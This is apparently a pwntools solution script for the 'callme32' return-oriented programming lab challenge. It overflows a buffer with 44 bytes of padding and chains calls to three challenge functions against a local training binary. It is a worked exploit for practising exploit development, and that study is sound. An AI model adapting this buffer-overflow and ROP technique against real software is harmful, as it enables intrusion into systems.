from pwn import *

context.binary = elf = ELF('./callme32')
context.log_level = 'debug'

rop = ROP(elf)
rop.callme_one(0xdeadbeef, 0xcafebabe, 0xd00df00d)
rop.callme_two(0xdeadbeef, 0xcafebabe, 0xd00df00d)
rop.callme_three(0xdeadbeef, 0xcafebabe, 0xd00df00d)

payload = b'A' * 44 + rop.chain()

p = process()
p.clean()
p.sendline(payload)
p.recv()
p.interactive()